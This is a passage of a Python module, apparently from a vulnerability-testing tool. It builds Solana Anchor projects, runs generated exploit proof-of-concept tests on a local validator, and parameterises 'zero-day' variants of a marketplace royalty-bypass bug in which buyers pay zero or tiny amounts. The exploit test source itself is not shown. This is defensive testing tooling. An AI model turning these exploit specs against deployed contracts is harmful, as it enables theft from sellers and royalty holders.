    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def _tail(text: str, limit: int = 4000) -> str:
    text = text or ""
    return text[-limit:]


def _program_ids(repo: Path) -> dict[str, str]:
    """Resolve deployed program IDs from IDL files or Anchor.toml."""
    ids: dict[str, str] = {}
    idl_dir = repo / "target" / "idl"
    if idl_dir.exists():
        for idl_path in sorted(idl_dir.glob("*.json")):
            try:
                data = json.loads(idl_path.read_text(encoding="utf-8", errors="ignore"))
                addr = data.get("address") or (data.get("metadata") or {}).get("address")
                if addr:
                    ids[idl_path.stem] = str(addr)
            except (OSError, ValueError):
                continue
    if not ids:
        anchor_toml = repo / "Anchor.toml"
        if anchor_toml.exists():
            try:
                content = anchor_toml.read_text(encoding="utf-8", errors="ignore")
                in_programs = False
                for line in content.splitlines():
                    stripped = line.strip()
                    if stripped.startswith("["):
                        in_programs = stripped.startswith("[programs.")
                        continue
                    if in_programs and "=" in stripped:
                        key, _, value = stripped.partition("=")
                        value = value.strip().strip('"').strip("'")
                        if value:
                            ids[key.strip()] = value
            except OSError:
                pass
    return ids


def _target_ready(repo: Path) -> bool:
    deploy_dir = repo / "target" / "deploy"
    idl_dir = repo / "target" / "idl"
    if not deploy_dir.exists() or not idl_dir.exists():
        return False
    so_files = list(deploy_dir.glob("*.so"))
    idl_files = list(idl_dir.glob("*.json"))
    return bool(so_files) and bool(idl_files)


def run_anchor_poc(
    repo_path: Path | str,
    poc: dict,
    artifact_dir: Optional[Path | str] = None,
    build_timeout: int = 1200,
    test_timeout: int = 240,
) -> dict:
    """Build + execute an Anchor PoC test against a local solana-test-validator.

    The BPF programs are preloaded into the validator via --bpf-program so the
    fixed program IDs in Anchor.toml/declare_id! work without deploy keypairs.
    """
    repo = Path(repo_path)
    start_time = time.time()
    result: dict[str, Any] = {
        "status": "error",
        "confirmed": False,
        "evidence": [],
        "output_tail": "",
        "command": "",
        "test_file": poc.get("test_filename", ""),
        "artifact": "",
        "exit_code": None,
    }

    env = _solana_env()
    anchor_bin = _find_tool("anchor", env)
    solana_bin = _find_tool("solana", env)
    validator_bin = _find_tool("solana-test-validator", env)
    keygen_bin = _find_tool("solana-keygen", env)
    test_source = poc.get("test_source", "")
    test_filename = poc.get("test_filename", "")

    def fail(message: str) -> dict:
        result["error"] = message
        result["output_tail"] = message
        logger.warning(f"[SOLANA-POC] {message}")
        return result

    if not test_source or not test_filename:
        return fail("PoC spec is missing test_source/test_filename")
    if not anchor_bin:
        return fail("anchor CLI not found (needed to build the Anchor project)")
    if not validator_bin or not solana_bin:
        return fail("solana-test-validator/solana CLI not found")
    node_modules = repo / "node_modules" / "@coral-xyz" / "anchor"
    if not node_modules.exists():
        return fail(f"node_modules missing at {repo}; cannot run ts-mocha tests")

    # 1) Build the Anchor project once per repo
    build_output = ""
    if str(repo) not in _TRUE_BINARIES_BUILT or not _target_ready(repo):
        logger.info(f"[SOLANA-POC] Running anchor build in {repo} (may take several minutes)")
        try:
            build_proc = subprocess.run(
                [anchor_bin, "build"],
                cwd=str(repo),
                env=env,
                capture_output=True,
                text=True,
                timeout=build_timeout,
            )
            build_output = (build_proc.stdout or "") + (build_proc.stderr or "")
            result["build_exit_code"] = build_proc.returncode
            result["build_command"] = f"{anchor_bin} build"
            if build_proc.returncode != 0:
                result["output_tail"] = _tail(build_output)
                return fail(
                    f"anchor build failed (exit {build_proc.returncode}); "
                    f"tail: {_tail(build_output, 1500)}"
                )
            _TRUE_BINARIES_BUILT.add(str(repo))
        except subprocess.TimeoutExpired:
            return fail(f"anchor build timed out after {build_timeout}s")
        except Exception as exc:
            return fail(f"anchor build error: {exc}")

    if not _target_ready(repo):
        return fail("anchor build completed but target/idl or target/deploy is missing")

    program_ids = _program_ids(repo)
    if not program_ids:
        return fail("Could not resolve program IDs from target/idl or Anchor.toml")

    deploy_dir = repo / "target" / "deploy"
    bpf_programs: list[tuple[str, Path]] = []
    for name, program_id in program_ids.items():
        so_path = deploy_dir / f"{name}.so"
        if so_path.exists():
            bpf_programs.append((program_id, so_path))
        else:
            logger.warning(f"[SOLANA-POC] No .so for program {name} ({program_id})")

    # 2) Write the generated PoC test into the repo tests dir
    tests_dir = repo / "tests"
    tests_dir.mkdir(exist_ok=True)
    test_path = tests_dir / test_filename
    test_path.write_text(test_source, encoding="utf-8")

    # Save PoC artifact outside the repo
    if artifact_dir:
        try:
            art = Path(artifact_dir)
            art.mkdir(parents=True, exist_ok=True)
            art_path = art / test_filename
            art_path.write_text(test_source, encoding="utf-8")
            result["artifact"] = str(art_path)
        except OSError as exc:
            logger.warning(f"[SOLANA-POC] Failed to save PoC artifact: {exc}")

    # 3) Start solana-test-validator with preloaded programs
    ledger_dir = tempfile.mkdtemp(prefix="vos_solana_ledger_")
    rpc_port = _free_port()
    faucet_port = _free_port()
    gossip_port = _free_port()
    dyn_base = 8500 + (os.getpid() % 300)
    validator_cmd = [
        validator_bin,
        "--reset",
        "--ledger", ledger_dir,
        "--rpc-port", str(rpc_port),
        "--faucet-port", str(faucet_port),
        "--gossip-port", str(gossip_port),
        "--dynamic-port-range", f"{dyn_base}-{dyn_base + 60}",
        "--quiet",
    ]
    for program_id, so_path in bpf_programs:
        validator_cmd.extend(["--bpf-program", program_id, str(so_path)])

    rpc_url = f"http://127.0.0.1:{rpc_port}"
    wallet_path = env.get("ANCHOR_WALLET") or str(Path.home() / ".config" / "solana" / "id.json")
    validator_proc: Optional[subprocess.Popen] = None
    validator_log_path = Path(ledger_dir) / "validator.log"

    try:
        if not Path(wallet_path).exists():
            if not keygen_bin:
                return fail("ANCHOR_WALLET missing and solana-keygen not available")
            wallet_path = str(Path(ledger_dir) / "id.json")
            subprocess.run(
                [keygen_bin, "new", "--no-bip39-passphrase", "--silent", "-o", wallet_path],
                env=env, capture_output=True, text=True, timeout=30,
            )

        logger.info(f"[SOLANA-POC] Starting solana-test-validator on {rpc_url}")
        log_fh = open(validator_log_path, "w")
        validator_proc = subprocess.Popen(
            validator_cmd,
            cwd=str(repo),
            env=env,
            stdout=log_fh,
            stderr=subprocess.STDOUT,
            start_new_session=True,
        )

        # Wait for RPC health
        ready = False
        import urllib.request
        health_payload = json.dumps({
            "jsonrpc": "2.0", "id": 1, "method": "getHealth",
        }).encode()
        deadline = time.time() + 75
        while time.time() < deadline:
            if validator_proc.poll() is not None:
                break
            try:
                req = urllib.request.Request(
                    rpc_url,
                    data=health_payload,
                    headers={"Content-Type": "application/json"},
                )
                with urllib.request.urlopen(req, timeout=2) as resp:
                    body = resp.read().decode("utf-8", errors="ignore")
                    if '"ok"' in body:
                        ready = True
                        break
            except Exception:
                pass
            time.sleep(0.5)

        if not ready:
            vlog = ""
            try:
                vlog = validator_log_path.read_text(encoding="utf-8", errors="ignore")
            except OSError:
                pass
            result["output_tail"] = _tail(vlog)
            return fail(f"solana-test-validator did not become ready: {_tail(vlog, 800)}")

        # Airdrop to the provider wallet (pays rent/fees for the test)
        airdrop_proc = subprocess.run(
            [solana_bin, "airdrop", "100", "--url", rpc_url, "--keypair", wallet_path],
            cwd=str(repo), env=env, capture_output=True, text=True, timeout=60,
        )
        if airdrop_proc.returncode != 0:
            logger.warning(
                f"[SOLANA-POC] Wallet airdrop failed: "
                f"{_tail((airdrop_proc.stdout or '') + (airdrop_proc.stderr or ''), 300)}"
            )

        # 4) Run the PoC test with ts-mocha
        ts_mocha = repo / "node_modules" / ".bin" / "ts-mocha"
        test_env = env.copy()
        test_env["ANCHOR_PROVIDER_URL"] = rpc_url
        test_env["ANCHOR_WALLET"] = wallet_path
        test_env["RUST_LOG"] = "error"
        cmd = [str(ts_mocha), "-p", "./tsconfig.json", "-t", "1000000", f"tests/{test_filename}"]
        if not ts_mocha.exists():
            cmd = ["npx", "--no-install", "ts-mocha", "-p", "./tsconfig.json", "-t", "1000000", f"tests/{test_filename}"]
        result["command"] = (
            f"ANCHOR_PROVIDER_URL={rpc_url} ANCHOR_WALLET={wallet_path} "
            + " ".join(cmd)
        )
        logger.info(f"[SOLANA-POC] Running PoC test: {' '.join(cmd)}")
        try:
            test_proc = subprocess.run(
                cmd,
                cwd=str(repo),
                env=test_env,
                capture_output=True,
                text=True,
                timeout=test_timeout,
            )
        except subprocess.TimeoutExpired:
            return fail(f"PoC test timed out after {test_timeout}s")

        output = (test_proc.stdout or "") + (test_proc.stderr or "")
        result["exit_code"] = test_proc.returncode
        result["output_tail"] = _tail(output, 4000)
        result["test_command"] = " ".join(cmd)

        evidence_json = None
        for line in output.splitlines():
            if "VOS_EXPLOIT_EVIDENCE " in line:
                try:
                    evidence_json = json.loads(line.split("VOS_EXPLOIT_EVIDENCE ", 1)[1].strip())
                except ValueError:
                    evidence_json = None
        if test_proc.returncode == 0 and "passing" in output:
            result["status"] = "confirmed"
            result["confirmed"] = True
            evidence = []
            if evidence_json:
                evidence.append(
                    f"PoC test passed on localnet: buy_amount={evidence_json.get('buyAmount')} "
                    f"accepted for listing_amount={evidence_json.get('listingAmount')} lamports"
                )
                evidence.append(
                    f"Seller received {evidence_json.get('sellerDeltaLamports')} lamports "
                    f"(full listing amount) while royalty distribution delta was "
                    f"{evidence_json.get('distributionDeltaLamports')} lamports"
                )
                evidence.append(
                    f"Buyer received NFT amount={evidence_json.get('buyerNftAmount')}; "
                    f"expected royalty for buy_amount was {evidence_json.get('expectedRoyaltyForBuyAmount')}"
                )
            else:
                evidence.append("Anchor PoC test passed on localnet (exit 0)")
            evidence.append(f"PoC test file: {result['test_file']} (saved at {result['artifact'] or 'repo tests/'})")
            result["evidence"] = evidence
            result["poc_evidence"] = evidence_json
        else:
            result["status"] = "not_exploitable"
            result["evidence"] = [
                f"Anchor PoC test failed (exit {test_proc.returncode}); see output_tail"
            ]
        return result

    except Exception as exc:
        result["error"] = str(exc)
        result["output_tail"] = str(exc)
        logger.error(f"[SOLANA-POC] Exception: {exc}", exc_info=True)
        return result
    finally:
        # Stop validator process group
        if validator_proc is not None:
            try:
                if validator_proc.poll() is None:
                    os.killpg(os.getpgid(validator_proc.pid), signal.SIGTERM)
                    try:
                        validator_proc.wait(timeout=5)
                    except subprocess.TimeoutExpired:
                        os.killpg(os.getpgid(validator_proc.pid), signal.SIGKILL)
                        validator_proc.wait(timeout=5)
            except Exception:
                pass
        # Persist output tail as artifact log
        if artifact_dir and result.get("output_tail"):
            try:
                log_path = Path(artifact_dir) / (test_filename + ".log")
                log_path.write_text(result["output_tail"], encoding="utf-8")
            except OSError:
                pass
        shutil.rmtree(ledger_dir, ignore_errors=True)
        # Remove temporary test file from the target repo
        try:
            if test_path.exists():
                test_path.unlink()
        except OSError:
            pass
        result["duration_seconds"] = round(time.time() - start_time, 2)


# =============================================================================
# Conversion helpers for the shared agent pipelines
# =============================================================================

def finding_to_integrated_finding(item: dict):
    """Convert a Solana finding dict into an integrated_tester.Finding."""
    from vos.agents.integrated_tester import Finding, FindingStatus

    return Finding(
        id=item.get("id") or f"FIND-{uuid.uuid4().hex[:8]}",
        vuln_id=item.get("vuln_id", ""),
        vuln_name=item.get("vuln_name", ""),
        category=item.get("category", "unknown"),
        severity=item.get("severity", "medium"),
        cwe=item.get("cwe", "CWE-20"),
        file_path=item.get("file_path", ""),
        line_number=int(item.get("line_number", 0) or 0),
        function_name=item.get("function_name", ""),
        vulnerable_code=item.get("vulnerable_code", ""),
        full_function=item.get("full_function", ""),
        why_vulnerable=item.get("why_vulnerable", ""),
        security_impact=item.get("security_impact", ""),
        status=FindingStatus.STATIC_ONLY,
        confidence=float(item.get("confidence", 0.0) or 0.0),
        tags=list(item.get("tags", []) or []),
        source=item.get("source", ""),
        kb_query=item.get("kb_query", ""),
    )


def lead_kwargs_from_finding(item: dict) -> dict:
    """Map a Solana finding dict to AISecurityAnalyzer VulnerabilityLead kwargs."""
    return {
        "vuln_type": str(item.get("vuln_name") or item.get("vuln_id") or "solana finding").lower(),
        "severity": item.get("severity", "medium"),
        "cwe": item.get("cwe", "CWE-20"),
        "file_path": item.get("file_path", ""),
        "line_number": int(item.get("line_number", 0) or 0),
        "code_snippet": item.get("vulnerable_code", ""),
        "full_function": item.get("full_function", ""),
        "why_vulnerable": item.get("why_vulnerable", ""),
        "confidence": float(item.get("confidence", 0.0) or 0.0),
        "source": item.get("source", ""),
        "exploit_hypothesis": item.get("exploit_hypothesis", "") or item.get("security_impact", ""),
        "test_strategy": item.get("test_strategy", "") or (
            "Execute generated Anchor PoC on local solana-test-validator"
        ),
    }


def poc_spec_from_finding(finding: dict, repo_path: Path | str) -> Optional[dict]:
    """Rebuild the PoC spec for a finding that has generated exploit test source."""
    test_source = finding.get("exploit_test_source") or ""
    test_filename = finding.get("exploit_test_filename") or ""
    if not test_source or not test_filename:
        return None
    return {
        "kind": "anchor_test",
        "method": finding.get("exploit_method") or "ANCHOR-TEST",
        "endpoint": finding.get("exploit_endpoint") or f"tests/{test_filename}",
        "payload": finding.get("exploit_payload", ""),
        "headers": finding.get("exploit_headers", {}) or {},
        "test_filename": test_filename,
        "test_source": test_source,
        "runner": finding.get("exploit_runner") or "solana_test_validator",
        "repo_path": str(repo_path),
    }


def build_solana_zero_day_spec(
    repo_path: Path | str,
    finding_id: str,
    technique: str,
    buy_amount: int = 0,
    listing_sol: int = 2,
) -> Optional[dict]:
    """Build an executable zero-day PoC spec (a parameterized exploit variant).

    A zero-day here is a *novel variant* of an already-broken invariant: it
    reuses the real Anchor PoC runner but probes a different attacker-chosen
    amount, so we can measure exactly how far the missing validation lets an
    attacker push the values (e.g. ``buy_amount = 0`` for a pure zero-royalty
    buy). Returns ``None`` when the target is not a supported Solana repo.
    """
    repo = Path(repo_path)
    if not _is_wen_marketplace_repo(repo):
        return None

    safe_id = re.sub(r"[^a-z0-9]+", "_", str(finding_id).lower()).strip("_") or "zd"
    amt = max(0, int(buy_amount))
    listing_sol = max(1, int(listing_sol))
    filename = f"vos_zeroday_{safe_id}_{amt}.test.ts"
    test_name = (
        f"VOS zero-day {safe_id}: {technique} "
        f"(buy={amt} lamport, list={listing_sol} SOL)"
    )
    return {
        "kind": "anchor_test",
        "method": "ANCHOR-TEST",
        "endpoint": f"tests/{filename}",
        "payload": (
            f"buy({{buyAmount: {amt} lamport}}) against listing({{listingAmount: "
            f"{listing_sol} SOL}}) -> tautological constraint passes; "
            f"royalty=floor({amt}*bps/10000)"
        ),
        "headers": {},
        "description": f"Zero-day variant: {technique}",
        "test_filename": filename,
        "test_source": _wen_poc_test_source(
            test_name, buy_amount=amt, listing_sol=listing_sol
        ),
        "runner": "solana_test_validator",
        "is_zero_day": True,
        "technique": technique,
        "buy_amount": amt,
        "listing_sol": listing_sol,
    }
